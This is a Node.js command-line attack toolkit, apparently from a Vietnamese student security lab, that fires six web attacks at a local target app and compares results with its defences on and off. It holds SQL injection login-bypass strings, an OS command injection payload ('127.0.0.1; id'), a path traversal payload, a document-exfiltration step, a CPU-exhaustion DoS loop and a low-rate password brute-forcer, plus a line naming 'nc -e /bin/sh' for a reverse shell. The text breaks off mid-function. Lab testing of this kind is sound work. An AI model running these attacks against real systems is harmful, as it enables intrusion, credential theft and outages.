#!/usr/bin/env node
/**
 * ============================================================================
 * PBL4 - Layer 7 Application Attack & Firewall Bypass CLI
 * Phụ trách: Hoàng Trung (TV3) - Target App & Tấn công L7 (Task W4-T3)
 * ============================================================================
 * 
 * Công cụ dòng lệnh độc lập mô phỏng 6 kịch bản tấn công Tầng Ứng dụng (L7):
 * 1. SQL Injection (Bypass Login admin' --)
 * 2. OS Command Injection (Chạy lệnh shell qua Ping: 127.0.0.1; id)
 * 3. Path Traversal (Leo thang thư mục đọc file nhạy cảm: ../../package.json)
 * 4. Confidential Document Exfiltration (Rò rỉ tài liệu mật ID=5 & Bắt Flag)
 * 5. Heavy API / CPU DoS (Vắt kiệt CPU qua vòng băm SHA-256)
 * 6. Low-rate Brute Force (Dò mật khẩu tần suất thấp 1 req/s lách Firewall mạng)
 * 
 * Hỗ trợ chế độ so sánh trước/sau khi bật Khiên L3 (Defense Toggle Verification).
 */

import { spawn } from 'node:child_process';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const DEFAULT_TARGET = process.env.TARGET_APP_URL || 'http://localhost:18000';

// Màu sắc ANSI terminal
const C = {
  reset: '\x1b[0m',
  bold: '\x1b[1m',
  dim: '\x1b[2m',
  red: '\x1b[31m',
  green: '\x1b[32m',
  yellow: '\x1b[33m',
  blue: '\x1b[34m',
  magenta: '\x1b[35m',
  cyan: '\x1b[36m',
  white: '\x1b[37m',
  bgRed: '\x1b[41m',
  bgGreen: '\x1b[42m',
  bgYellow: '\x1b[43m',
  bgBlue: '\x1b[44m',
};

function banner() {
  console.log(`
${C.cyan}${C.bold}╔══════════════════════════════════════════════════════════════════════╗
║               PBL4 - L7 APPLICATION ATTACK TOOLKIT                   ║
║         Kịch Bản Tấn Công Tầng Ứng Dụng & Vượt Tường Lửa (W4-T3)     ║
║                    Phụ trách: Hoàng Trung (TV3)                      ║
╚══════════════════════════════════════════════════════════════════════╝${C.reset}`);
}

function printUsage() {
  console.log(`
${C.bold}CÁCH SỬ DỤNG:${C.reset}
  node scripts/attack-l7.mjs [TÙY CHỌN]

${C.bold}TÙY CHỌN MỤC TIÊU:${C.reset}
  --target <url>       Địa chỉ Target Server (Mặc định: ${DEFAULT_TARGET})

${C.bold}CÁC ĐÒN TẤN CÔNG ĐỘC LẬP:${C.reset}
  --all                Chạy toàn bộ 6 kịch bản tấn công theo thứ tự
  --sqli               1. SQL Injection bypass đăng nhập (admin' --)
  --cmd                2. OS Command Injection thực thi shell (127.0.0.1; id)
  --traversal          3. Path Traversal leo thang thư mục (../../package.json)
  --exfil              4. Rò rỉ tài liệu mật & bóc tách Flag (Document ID=5)
  --dos                5. Heavy API DoS (Vắt kiệt CPU qua băm SHA-256)
  --brute              6. Low-rate Brute Force 1 req/s lách Firewall mạng

${C.bold}CHẾ ĐỘ TẤN CÔNG LIÊN TỤC (CONTINUOUS DEMO — TASK F3-T3):${C.reset}
  --continuous         Chạy vòng lặp tấn công L7 liên tục xen kẽ traffic hợp lệ (Ctrl+C để dừng)
  --rounds <N>         Số vòng lặp tối đa trong chế độ --continuous (0 = vô hạn)
  --interval <ms>      Khoảng nghỉ giữa các đòn tấn công (mặc định: 1500ms)
  --speed <mode>       Tốc độ vòng lặp nhanh: slow (2500ms) | normal (1500ms) | fast (500ms)
  --scenarios <csv>    Chọn kịch bản chạy (mặc định: sqli,cmd,traversal,exfil,dos,brute)
  --no-client-bot      Tắt tiến trình traffic hợp lệ ClientBot chạy nền

${C.bold}KIỂM SOÁT PHÒNG THỦ KHIÊN L3 & L7 IP BLOCKLIST:${C.reset}
  --status             Xem trạng thái hiện tại của Khiên L3 trên Target Server
  --enable             BẬT toàn bộ Khiên L3 (SECURED)
  --disable            TẮT toàn bộ Khiên L3 (VULNERABLE)
  --toggle [flag]      Đảo Master L3 hoặc cờ con (anti_sqli, rate_limit, input_sanitization, auto_block)
  --auto-block <on|off> Bật/tắt chế độ tự động ban IP tầng ứng dụng L7
  --blocklist          Xem danh sách IP đang bị chặn tại tầng L7
  --block-ip <ip>      Chặn thủ công một địa chỉ IP tại tầng L7
  --unblock-ip <ip>    Gỡ chặn một địa chỉ IP tại tầng L7
  --compare            ${C.yellow}Chạy đòn đánh so sánh 2 vòng: Khiên TẮT vs Khiên BẬT (4 kịch bản đầy đủ)${C.reset}
  --demo               ${C.yellow}Chạy so sánh tinh gọn L3 cho hội đồng: SQLi (Chính) + Heavy CPU DoS [BACKUP]${C.reset}

${C.bold}VÍ DỤ:${C.reset}
  node scripts/attack-l7.mjs --all
  node scripts/attack-l7.mjs --continuous --target http://192.168.1.20:18000 --speed normal
  node scripts/attack-l7.mjs --auto-block on --target http://192.168.1.20:18000
  node scripts/attack-l7.mjs --compare
  ./scripts/attack-l7.sh --all
`);
}

// Helper gửi HTTP Request có đo thời gian
async function sendRequest(baseUrl, path, options = {}) {
  const url = `${baseUrl.replace(/\/+$/, '')}${path}`;
  const start = performance.now();
  try {
    const res = await fetch(url, {
      ...options,
      headers: {
        'User-Agent': 'PBL4-L7-Attack-CLI/1.0',
        Accept: 'application/json, text/plain, */*',
        ...(options.headers || {}),
      },
      signal: AbortSignal.timeout(options.timeout || 10000),
    });
    const latency = Math.round((performance.now() - start) * 10) / 10;
    const contentType = res.headers.get('content-type') || '';
    let body = null;
    let rawText = '';
    if (contentType.includes('application/json')) {
      body = await res.json();
      rawText = JSON.stringify(body);
    } else {
      rawText = await res.text();
      body = rawText;
    }
    return {
      ok: res.ok,
      status: res.status,
      headers: res.headers,
      body,
      rawText,
      latency,
      error: null,
    };
  } catch (err) {
    const latency = Math.round((performance.now() - start) * 10) / 10;
    return {
      ok: false,
      status: 0,
      headers: new Headers(),
      body: null,
      rawText: '',
      latency,
      error: err.message || String(err),
    };
  }
}

// ----------------------------------------------------------------------------
// CÁC HÀM ĐIỀU KHIỂN PHÒNG THỦ (DEFENSE CONTROLS)
// ----------------------------------------------------------------------------
async function getDefenseStatus(target) {
  const res = await sendRequest(target, '/api/defense/status');
  if (!res.ok) {
    throw new Error(`Không thể kết nối đến Target Server (${target}): HTTP ${res.status} ${res.error || ''}`);
  }
  return res.body?.flags;
}

async function setDefenseShield(target, enabled) {
  const res = await sendRequest(target, '/api/defense/toggle', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({}),
  });
  // Nếu trạng thái chưa như mong muốn thì set thẳng
  const current = await getDefenseStatus(target);
  if (current.l3_master !== enabled) {
    await sendRequest(target, '/api/defense/toggle', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({}),
    });
  }
  return await getDefenseStatus(target);
}

function displayShieldStatus(flags) {
  console.log(`\n${C.bold}--- TRẠNG THÁI KHIÊN L3 TRÊN TARGET SERVER ---${C.reset}`);
  console.log(`  Master Shield (Toàn bộ):  ${flags.l3_master ? C.green + '● BẬT (SECURED)' : C.red + '○ TẮT (VULNERABLE)'}${C.reset}`);
  console.log(`  Anti-SQLi (Prepared Stmt): ${flags.anti_sqli ? C.green + '● BẬT' : C.red + '○ TẮT'}${C.reset}`);
  console.log(`  Input Sanitization:        ${flags.input_sanitization ? C.green + '● BẬT' : C.red + '○ TẮT'}${C.reset}`);
  console.log(`  Dynamic Rate Limiting:     ${flags.rate_limit ? C.green + '● BẬT' : C.red + '○ TẮT'}${C.reset}`);
  if (typeof flags.auto_block === 'boolean') {
    console.log(`  L7 Auto-Block (IP Ban):    ${flags.auto_block ? C.green + '● BẬT' : C.red + '○ TẮT'}${C.reset}`);
  }
}

function isL7IpBanResponse(res) {
  return res.status === 403 && res.body?.shield === 'L3_IP_BLOCKLIST_ACTIVE';
}

function logL7IpBan(res) {
  const mode = res.body?.block_mode || 'AUTO';
  console.log(`  ${C.bgGreen}${C.white} PHÒNG THỦ THÀNH CÔNG (L7 IP BAN - ${mode}) ${C.reset}`);
  console.log(`  • Mã phản hồi: ${C.yellow}HTTP 403 Forbidden${C.reset} (${res.latency}ms)`);
  console.log(`  • IP bị chặn:  ${C.cyan}${res.body?.client_ip || 'N/A'}${C.reset} | Rule: ${C.yellow}${res.body?.rule_id || 'MANUAL'}${C.reset}`);
  console.log(`  • Lý do:       "${res.body?.reason || res.body?.message}"`);
  return { success: true, bypassed: false, ipBanned: true, status: 403, blockMode: mode };
}

// ----------------------------------------------------------------------------
// KỊCH BẢN 1: SQL INJECTION (CHUỖI XÁC MINH 7 BƯỚC)
// ----------------------------------------------------------------------------
const SQLI_VERIFICATION_PROBES = [
  { index: 1, label: 'numeric_or', username: '1 OR 1=1', password: 'probe_1_password' },
  { index: 2, label: 'dquote_hash', username: 'admin" #', password: 'probe_2_password' },
  { index: 3, label: 'squote_hash', username: "admin' #", password: 'probe_3_password' },
  { index: 4, label: 'union_3col', username: "' UNION SELECT 1,2,3 --", password: 'probe_4_password' },
  { index: 5, label: 'sqlite_dash_comment', username: "admin' --", password: 'probe_5_password' },
];

async function attackSqli(target) {
  console.log(`\n${C.bold}${C.blue}▶ [KỊCH BẢN 1] SQL INJECTION — CHUỖI XÁC MINH 7 BƯỚC${C.reset}`);
  console.log(`${C.dim}  Step 0: GET /api/admin/vault (không token) → Probes #1–#5 (400ms) → Profile & Vault${C.reset}`);

  // Step 0: Baseline vault lock check
  const step0 = await sendRequest(target, '/api/admin/vault');
  if (isL7IpBanResponse(step0)) {
    return { ...logL7IpBan(step0), vaultAccessed: false, baselineLocked401: false };
  }
  const baselineLocked401 = step0.status === 401;
  console.log(
    `  [Step 0] GET /api/admin/vault (no token) → HTTP ${step0.status} (${step0.latency}ms) ${
      baselineLocked401 ? C.green + '[LOCKED 401]' : C.yellow + '[NOT 401]'
    }${C.reset}`,
  );
  if (step0.status === 0) {
    console.log(`  ${C.red}✖ Không thể kết nối tới Target: ${step0.error}${C.reset}`);
    return { success: false, bypassed: false, status: 0, error: step0.error, vaultAccessed: false, baselineLocked401: false };
  }

  let stolenToken = null;
  let lastStatus = step0.status;
  let sqlErrCount = 0;

  for (let i = 0; i < SQLI_VERIFICATION_PROBES.length; i++) {
    if (i > 0) {
      await new Promise((r) => setTimeout(r, 400));
    }
    const probe = SQLI_VERIFICATION_PROBES[i];
    const res = await sendRequest(target, '/api/auth/login', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ username: probe.username, password: probe.password }),
    });
    lastStatus = res.status;

    if (isL7IpBanResponse(res)) {
      console.log(`  [Probe #${probe.index}] ${probe.label} ("${probe.username}") → ${C.magenta}IP_BANNED (403)${C.reset}`);
      return { ...logL7IpBan(res), vaultAccessed: false, baselineLocked401 };
    }

    const msg = String(res.body?.message || '');
    if (res.status === 200 && res.body?.access_token) {
      stolenToken = res.body.access_token;
      console.log(`  [Probe #${probe.index}] ${probe.label} ("${probe.username}") → ${C.red}${C.bold}BYPASSED (200 OK)${C.reset} (${res.latency}ms)`);
      break;
    } else if (res.status === 429) {
      console.log(`  [Probe #${probe.index}] ${probe.label} ("${probe.username}") → ${C.yellow}RATE_LIMITED (429)${C.reset} (${res.latency}ms)`);
    } else if (res.status === 401 && /lỗi cú pháp|syntax/i.test(msg)) {
      sqlErrCount++;
      console.log(`  [Probe #${probe.index}] ${probe.label} ("${probe.username}") → ${C.yellow}SQL_ERR (401)${C.reset} (${res.latency}ms) — "${msg}"`);
    } else if (res.status === 401) {
      const tag = probe.index <= 2 ? 'MISS' : 'BLOCKED';
      const color = probe.index <= 2 ? C.dim : C.green;
      console.log(`  [Probe #${probe.index}] ${probe.label} ("${probe.username}") → ${color}${tag} (401)${C.reset} (${res.latency}ms)`);
    } else {
      console.log(`  [Probe #${probe.index}] ${probe.label} ("${probe.username}") → ${C.red}ERROR (${res.status})${C.reset} ${res.error || msg}`);
    }
  }

  if (stolenToken) {
    const authHeaders = { Authorization: `Bearer ${stolenToken}` };
    const step6 = await sendRequest(target, '/api/auth/profile', { headers: authHeaders });
    const role = step6.body?.user?.role;
    const profileVerified = step6.status === 200 && role === 'admin';
    console.log(
      `  [Step 6] GET /api/auth/profile → HTTP ${step6.status} (${step6.latency}ms) ${
        profileVerified ? C.red + '[ADMIN VERIFIED]' : C.yellow + '[UNVERIFIED]'
      }${C.reset}`,
    );

    const step7 = await sendRequest(target, '/api/admin/vault', { headers: authHeaders });
    const vaultAccessed = step7.status === 200 && step7.body?.status === 'success';
    console.log(
      `  [Step 7] GET /api/admin/vault → HTTP ${step7.status} (${step7.latency}ms) ${
        vaultAccessed ? C.red + '[VAULT ACCESSED]' : C.yellow + '[DENIED]'
      }${C.reset}`,
    );

    if (vaultAccessed) {
      const step7b = await sendRequest(target, '/api/admin/vault/env-file', { headers: authHeaders });
      if (step7b.status === 200) {
        const disp = step7b.headers?.get?.('content-disposition') || '';
        const fnMatch = disp.match(/filename="?([^";]+)"?/i);
        const filename = fnMatch?.[1]?.trim() || 'lab-db-mock.env';
        const bytes = Buffer.byteLength(step7b.rawText || '', 'utf8');
        console.log(
          `  [Step 7b] GET /api/admin/vault/env-file -> HTTP 200 (${filename}, ${bytes} bytes)`,
        );
      }
    }

    console.log(`  ${C.bgRed}${C.white} KHAI THÁC THÀNH CÔNG (PROVEN_ADMIN_BYPASS) ${C.reset}`);
    if (vaultAccessed && step7.body?.mock_db_env?.raw_preview) {
      const rawPreview = String(step7.body.mock_db_env.raw_preview);
      const lines = rawPreview.split(/\r?\n/);
      console.log(`  • Vault preview (mock_db_env):`);
      for (const line of lines) {
        if (line.includes('LAB_VERIFICATION_TOKEN')) {
          console.log(`      ${C.yellow}${C.bold}${line}${C.reset}`);
        } else {
          console.log(`      ${C.dim}${line}${C.reset}`);
        }
      }
    }
    return { success: true, bypassed: true, status: 200, vaultAccessed, baselineLocked401 };
  }

  if (lastStatus === 401 || lastStatus === 429) {
    console.log(`  ${C.bgGreen}${C.white} PHÒNG THỦ THÀNH CÔNG (BLOCKED_BY_SHIELD) ${C.reset}`);
    console.log(`  • SQL syntax errors: ${sqlErrCount} | Vault: LOCKED`);
    console.log(`  ${C.green}→ Khiên Anti-SQLi BẬT: Prepared Statement (?) chặn đứng chuỗi 5 probe!${C.reset}`);
    return { success: true, bypassed: false, status: lastStatus, vaultAccessed: false, baselineLocked401 };
  }

  console.log(`  ${C.red}✖ Kết quả không xác định: HTTP ${lastStatus}${C.reset}`);
  return { success: false, bypassed: false, status: lastStatus, vaultAccessed: false, baselineLocked401 };
}

// ----------------------------------------------------------------------------
// KỊCH BẢN 2: OS COMMAND INJECTION
// ----------------------------------------------------------------------------
async function attackCommandInjection(target) {
  console.log(`\n${C.bold}${C.blue}▶ [KỊCH BẢN 2] OS COMMAND INJECTION (MỞ ĐƯỜNG REVERSE SHELL)${C.reset}`);
  console.log(`${C.dim}  Mục tiêu: GET /api/system/network-ping?host=127.0.0.1; id${C.reset}`);
  console.log(`${C.dim}  Mục đích: Tiêm ký tự phân tách lệnh ';' để thực thi lệnh nhân Linux trên máy chủ${C.reset}`);

  const hostPayload = '127.0.0.1; id';
  const res = await sendRequest(target, `/api/system/network-ping?host=${encodeURIComponent(hostPayload)}`);

  if (isL7IpBanResponse(res)) {
    return logL7IpBan(res);
  }
  if (res.status === 200 && res.body?.command_injection_bypassed) {
    console.log(`  ${C.bgRed}${C.white} KHAI THÁC THÀNH CÔNG (VULNERABLE) ${C.reset}`);
    console.log(`  • Mã phản hồi: ${C.green}HTTP 200 OK${C.reset} (${res.latency}ms)`);
    console.log(`  • Header cảnh báo: ${C.yellow}${res.headers.get('x-security-warning') || 'N/A'}${C.reset}`);
    console.log(`  • Lệnh được thực thi: ${C.cyan}${res.body.command}${C.reset}`);
    console.log(`  • Kết quả Shell trả về:\n${C.magenta}    ${(res.body.output || res.body.stdout || '').split('\n').join('\n    ')}${C.reset}`);
    console.log(`  ${C.red}→ Hacker có thể lợi dụng endpoint này để gọi 'nc -e /bin/sh' mở Reverse Shell!${C.reset}`);
    return { success: true, bypassed: true, status: res.status };
  } else if (res.status === 400 && res.body?.shield === 'L3_COMMAND_INJECTION_BLOCKED') {
    console.log(`  ${C.bgGreen}${C.white} PHÒNG THỦ THÀNH CÔNG (BLOCKED) ${C.reset}`);
    console.log(`  • Mã phản hồi: ${C.yellow}HTTP 400 Bad Request${C.reset} (${res.latency}ms)`);
    console.log(`  • Khiên kích hoạt: ${C.green}${res.body.shield}${C.reset}`);
    console.log(`  • Lý do từ chối: "${res.body.message}"`);
    console.log(`  ${C.green}→ Bộ lọc Input Sanitization đã phát hiện ký tự nguy hiểm [;] và chặn đứng lệnh shell!${C.reset}`);
    return { success: true, bypassed: false, status: res.status };
  } else {
    console.log(`  • Kết quả: HTTP ${res.status} (${res.latency}ms) - Output: ${res.rawText.substring(0, 100)}`);
    return { success: false, status: res.status };
  }
}

// ----------------------------------------------------------------------------
// KỊCH BẢN 3: PATH TRAVERSAL
// ----------------------------------------------------------------------------
async function attackPathTraversal(target) {
  console.log(`\n${C.bold}${C.blue}▶ [KỊCH BẢN 3] PATH TRAVERSAL (LEO THANG THƯ MỤC)${C.reset}`);
  console.log(`${C.dim}  Mục tiêu: GET /api/files/download?name=../../package.json${C.reset}`);
  console.log(`${C.dim}  Mục đích: Lợi dụng '../' để thoát khỏi thư mục /public và đọc file cấu hình máy chủ${C.reset}`);

  const traversalPayload = '../../package.json';
  const res = await sendRequest(target, `/api/files/download?name=${encodeURIComponent(traversalPayload)}`);

  if (isL7IpBanResponse(res)) {
    return logL7IpBan(res);
  }
  if (res.status === 200) {
    console.log(`  ${C.bgRed}${C.white} KHAI THÁC THÀNH CÔNG (VULNERABLE) ${C.reset}`);
    console.log(`  • Mã phản hồi: ${C.green}HTTP 200 OK${C.reset} (${res.latency}ms)`);
    console.log(`  • Kích thước tệp đọc được: ${res.rawText.length} bytes`);
    console.log(`  • Trích xuất nội dung đọc lén được:`);
    console.log(`${C.cyan}    ${res.rawText.substring(0, 150).split('\n').join('\n    ')}...${C.reset}`);
    console.log(`  ${C.red}→ Hệ thống không kiểm tra biên thư mục, dữ liệu nhạy cảm của server bị lộ!${C.reset}`);
    return { success: true, bypassed: true, status: res.status };
  } else if (res.status === 400 && res.body?.shield === 'L3_INPUT_SANITIZATION_ACTIVE') {
    console.log(`  ${C.bgGreen}${C.white} PHÒNG THỦ THÀNH CÔNG (BLOCKED) ${C.reset}`);
    console.log(`  • Mã phản hồi: ${C.yellow}HTTP 400 Bad Request${C.reset} (${res.latency}ms)`);
    console.log(`  • Khiên kích hoạt: ${C.green}${res.body.shield}${C.reset}`);
    console.log(`  • Thông điệp từ chối: "${res.body.message}"`);
    console.log(`  ${C.green}→ Khiên Sanitization phát hiện chuỗi '../' và chặn truy cập ngoài phạm vi cho phép!${C.reset}`);
    return { success: true, bypassed: false, status: res.status };
  } else {
    console.log(`  • Kết quả: HTTP ${res.status} (${res.latency}ms) - ${res.rawText.substring(0, 100)}`);
    return { success: false, status: res.status };
  }
}

// ----------------------------------------------------------------------------
// KỊCH BẢN 4: CONFIDENTIAL DATA EXFILTRATION
// ----------------------------------------------------------------------------
async function attackDataExfiltration(target) {
  console.log(`\n${C.bold}${C.blue}▶ [KỊCH BẢN 4] RÒ RỈ TÀI LIỆU MẬT & BÓC TÁCH FLAG (DATA EXFILTRATION)${C.reset}`);
  console.log(`${C.dim}  Mục tiêu: GET /api/documents/5/download (Bản vẽ phần cứng R&D mật)${C.reset}`);
  console.log(`${C.dim}  Mục đích: Tải tài liệu bí mật nội bộ bị gắn cờ is_confidential=1 để đánh cắp Flag${C.reset}`);

  const res = await sendRequest(target, '/api/documents/5/download');

  if (isL7IpBanResponse(res)) {
    return logL7IpBan(res);
  }
  if (res.status === 200) {
    const hasFlag = res.rawText.includes('FLAG{');
    console.log(`  ${C.bgRed}${C.white} KHAI THÁC THÀNH CÔNG (VULNERABLE) ${C.reset}`);
    console.log(`  • Mã phản hồi: ${C.green}HTTP 200 OK${C.reset} (${res.latency}ms)`);
    console.log(`  • Cảnh báo an ninh: ${C.yellow}${res.headers.get('x-security-warning') || 'Confidential-Leak'}${C.reset}`);
    if (hasFlag) {
      const match = res.rawText.match(/FLAG\{[^}]+\}/);
      console.log(`  • ${C.bgYellow}${C.white} 🚩 CHIẾM ĐƯỢC FLAG BẢO MẬT: ${match ? match[0] : 'FLAG'} ${C.reset}`);
    }
    console.log(`  ${C.red}→ Tài liệu nghiên cứu mật bị rò rỉ hoàn toàn ra ngoài mạng!${C.reset}`);
    return { success: true, bypassed: true, status: res.status };
  } else if (res.status === 403 && res.body?.shield === 'L3_CONFIDENTIAL_POLICY_ACTIVE') {
    console.log(`  ${C.bgGreen}${C.white} PHÒNG THỦ THÀNH CÔNG (BLOCKED) ${C.reset}`);
    console.log(`  • Mã phản hồi: ${C.yellow}HTTP 403 Forbidden${C.reset} (${res.latency}ms)`);
    console.log(`  • Khiên kích hoạt: ${C.green}${res.body.shield}${C.reset}`);
    console.log(`  • Chính sách bảo vệ: "${res.body.message}"`);
    console.log(`  ${C.green}→ Chính sách kiểm soát truy cập L3 đã ngăn chặn việc tải tài liệu mật!${C.reset}`);
    return { success: true, bypassed: false, status: res.status };
  } else {
    console.log(`  • Kết quả: HTTP ${res.status} (${res.latency}ms) - ${res.rawText.substring(0, 100)}`);
    return { success: false, status: res.status };
  }
}

// ----------------------------------------------------------------------------
// KỊCH BẢN 5: HEAVY API / CPU DoS
// ----------------------------------------------------------------------------
async function attackHeavyDos(target) {
  console.log(`\n${C.bold}${C.blue}▶ [KỊCH BẢN 5] HEAVY ENDPOINT DoS (VẮT KIỆT CPU BẰNG BĂM SHA-256)${C.reset}`);
  console.log(`${C.dim}  Mục tiêu: Bắn chùm request tốn tải CPU: GET /api/reports/analytics?iterations=150000${C.reset}`);
  console.log(`${C.dim}  Mục đích: Ép Node.js Event Loop xử lý băm mật mã liên tục, kiểm chứng Dynamic Rate Limit${C.reset}`);

  console.log(`  Bắn chuỗi 12 request tính toán nặng liên tiếp...`);
  const results = [];
  let blockedCount = 0;
  let ipBannedCount = 0;
  let successCount = 0;

  for (let i = 1; i <= 12; i++) {
    const res = await sendRequest(target, '/api/reports/analytics?iterations=120000');
    if (res.status === 200) {
      successCount++;
      process.stdout.write(`${C.green}✓${C.reset}`);
    } else if (isL7IpBanResponse(res)) {
      ipBannedCount++;
      process.stdout.write(`${C.magenta}✖${C.reset}`);
    } else if (res.status === 429) {
      blockedCount++;
      process.stdout.write(`${C.red}⛔${C.reset}`);
    } else {
      process.stdout.write(`${C.yellow}?${C.reset}`);
    }
    results.push(res);
  }
  console.log('');

  if (ipBannedCount > 0) {
    const bannedRes = results.find(isL7IpBanResponse);
    return logL7IpBan(bannedRes);
  }

  const firstSuccess = results.find((r) => r.status === 200);
  const firstBlocked = results.find((r) => r.status === 429);

  if (firstSuccess) {
    console.log(`  • Thời gian xử lý phép toán CPU: ${C.yellow}${firstSuccess.body?.computation_time_ms || firstSuccess.latency}ms${C.reset}`);
    console.log(`  • Mức tải CPU máy chủ: ${C.magenta}${firstSuccess.body?.server_load || 'HIGH'}${C.reset}`);
  }

  if (blockedCount > 0) {
    console.log(`  ${C.bgGreen}${C.white} PHÒNG THỦ RATE LIMIT THÀNH CÔNG ${C.reset}`);
    console.log(`  • Đã chặn: ${C.bold}${blockedCount}/12${C.reset} request với mã ${C.yellow}HTTP 429 Too Many Requests${C.reset}`);
    console.log(`  • Khiên kích hoạt: ${C.green}${firstBlocked?.body?.shield || 'L3_RATE_LIMIT_ACTIVE'}${C.reset}`);
    console.log(`  ${C.green}→ Cửa sổ trượt (Sliding Window Log) đã bóp nghẹt đòn DoS, bảo vệ Event Loop!${C.reset}`);
    return { success: true, bypassed: false, blockedCount };
  } else {
    console.log(`  ${C.bgRed}${C.white} KHAI THÁC THÀNH CÔNG (RATE LIMIT TẮT) ${C.reset}`);
    console.log(`  • Toàn bộ 12/12 request đều ép CPU thực thi băm SHA-256 thành công (Không bị chặn 429)`);
    console.log(`  ${C.red}→ Máy chủ đang chịu tải cao, có nguy cơ treo dịch vụ nếu bị spam liên tục!${C.reset}`);
    return { success: true, bypassed: true, blockedCount: 0 };
  }
}

// ----------------------------------------------------------------------------
// KỊCH BẢN 6: LOW-RATE BRUTE FORCE
// ----------------------------------------------------------------------------
async function attackLowRateBruteForce(target) {
  console.log(`\n${C.bold}${C.blue}▶ [KỊCH BẢN 6] LOW-RATE BRUTE FORCE (LÁCH QUA TƯỜNG LỬA MẠNG)${C.reset}`);
  console.log(`${C.dim}  Mục tiêu: Dò mật khẩu với tần suất thấp (~1 req/s) vào POST /api/auth/login${C.reset}`);
  console.log(`${C.dim}  Nguyên lý: Tường lửa L1 (iptables) chỉ chặn bão > 50 pps. Tấn công chậm rãi lách qua L1,${C.reset}`);
  console.log(`${C.dim}            chỉ có Khiên L3 (Dynamic Rate Limiting) mới có thể phát hiện và bóp nghẹt.${C.reset}`);

  const passwords = [
    '123456',
    'password',
    'admin123',
    'qwerty',
    'engineer2026',
    'pass123', // Mật khẩu đúng của engineer_user
  ];

  console.log(`  Tiến hành thử ${passwords.length} mật khẩu cho tài khoản [engineer_user] cách nhau 600ms...`);

  let cracked = false;
  let rateLimited = false;
  let ipBannedRes = null;

  for (let i = 0; i < passwords.length; i++) {
    const pwd = passwords[i];
    const res = await sendRequest(target, '/api/auth/login', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ username: 'engineer_user', password: pwd }),
    });

    if (isL7IpBanResponse(res)) {
      console.log(`  [Thử ${i + 1}/${passwords.length}] Password: "${pwd}" → ${C.magenta}BỊ BAN IP TẦNG L7 (HTTP 403)!${C.reset}`);
      ipBannedRes = res;
      break;
    } else if (res.status === 200 && res.body?.access_token) {
      console.log(`  [Thử ${i + 1}/${passwords.length}] Password: "${pwd}" → ${C.green}MẬT KHẨU ĐÚNG! Đăng nhập thành công (HTTP 200)${C.reset}`);
      cracked = true;
      break;
    } else if (res.status === 429) {
      console.log(`  [Thử ${i + 1}/${passwords.length}] Password: "${pwd}" → ${C.red}BỊ CHẶN BỞI KHIÊN L3 RATE LIMIT (HTTP 429)!${C.reset}`);
      rateLimited = true;
      break;
    } else {
      console.log(`  [Thử ${i + 1}/${passwords.length}] Password: "${pwd}" → ${C.yellow}Sai mật khẩu (HTTP 401)${C.reset}`);
    }

    // Nghỉ 600ms giữa các lần thử (mô phỏng low-rate)
    await new Promise((r) => setTimeout(r, 600));
  }

  if (ipBannedRes) {
    return logL7IpBan(ipBannedRes);
  } else if (rateLimited) {
    console.log(`  ${C.bgGreen}${C.white} PHÒNG THỦ THÀNH CÔNG ${C.reset}`);
    console.log(`  ${C.green}→ Đòn Brute Force lách qua được tường lửa L1 nhưng bị chặn đứng bởi Khiên L3!${C.reset}`);
    return { success: true, bypassed: false, status: 429 };
  } else if (cracked) {
    console.log(`  ${C.bgRed}${C.white} KHAI THÁC THÀNH CÔNG ${C.reset}`);
    console.log(`  ${C.red}→ Kẻ tấn công đã dò ra mật khẩu hợp lệ của người dùng qua tấn công tần suất thấp!${C.reset}`);
    return { success: true, bypassed: true, status: 200 };
  }
  return { success: true, bypassed: false, status: 401 };
}

// ----------------------------------------------------------------------------
// CHẾ ĐỘ CHẠY LIÊN TỤC XEN KẼ TRAFFIC HỢP LỆ (CONTINUOUS L7 RUNNER - F3-T3)
// ----------------------------------------------------------------------------
async function sendLegitimateTrafficBurst(target) {
  const normalHeaders = {
    'User-Agent': 'ElectroShop-Customer/1.0 (Legitimate Traffic)',
    'X-Telemetry-Visible': '1',
  };
  const endpoints = [
    '/api/products',
    '/api/products?category=vi-dieu-khien',
    `/api/system/ping?t=${Date.now()}&echo=customer_ok`,
  ];
  let okCount = 0;
  for (const ep of endpoints) {
    const res = await sendRequest(target, ep, { headers: normalHeaders, timeout: 4000 });
    if (res.ok) okCount++;
  }
  console.log(`  ${C.green}● [NORMAL TRAFFIC]${C.reset} Đã gửi ${okCount}/${endpoints.length} request mua hàng hợp lệ tới ElectroShop.`);
  return okCount;
}

function spawnClientBotBackground(target, intervalSec = 2.0) {
  const botScript = path.resolve(__dirname, '../target-app/agents/client_bot.py');
  if (!fs.existsSync(botScript)) {
    return null;
  }
  try {
    const child = spawn(
      'python3',
      [botScript, '--target', target, '--interval', String(intervalSec), '--probe-file', ''],
      {
        stdio: 'ignore',
        detached: false,
      },
    );
    child.on('error', () => {
      // Nếu máy không có python3, vẫn tiếp tục bằng normal traffic burst tích hợp sẵn
    });
    return child;
  } catch {
    return null;
  }
}

async function runContinuousMode(target, options) {
  const scenarioMap = {
    sqli: () => attackSqli(target),
    cmd: () => attackCommandInjection(target),
    traversal: () => attackPathTraversal(target),
    exfil: () => attackDataExfiltration(target),
    dos: () => attackHeavyDos(target),
    brute: () => attackLowRateBruteForce(target),
  };

  const selected = options.scenarios
    .map((s) => s.trim().toLowerCase())
    .filter((s) => s in scenarioMap);

  if (selected.length === 0) {
    console.error(`${C.red}✖ Không có kịch bản hợp lệ trong --scenarios.${C.reset}`);
    process.exit(1);
  }

  let stopped = false;
  const stats = {
    rounds: 0,
    normalRequests: 0,
    attacksTotal: 0,
    exploited: 0,
    blockedShield: 0,
    blockedIpBan: 0,
  };

  const clientBotProc = options.withClientBot
    ? spawnClientBotBackground(target, Math.max(1.0, options.intervalMs / 1000))
    : null;

  const handleStop = () => {
    if (!stopped) {
      stopped = true;
      console.log(`\n${C.yellow}→ Nhận tín hiệu dừng. Đang kết thúc Continuous L7 Runner...${C.reset}`);
    }
  };
  process.on('SIGINT', handleStop);
  process.on('SIGTERM', handleStop);

  console.log(`\n${C.magenta}${C.bold}══════════════════════════════════════════════════════════════════════${C.reset}`);
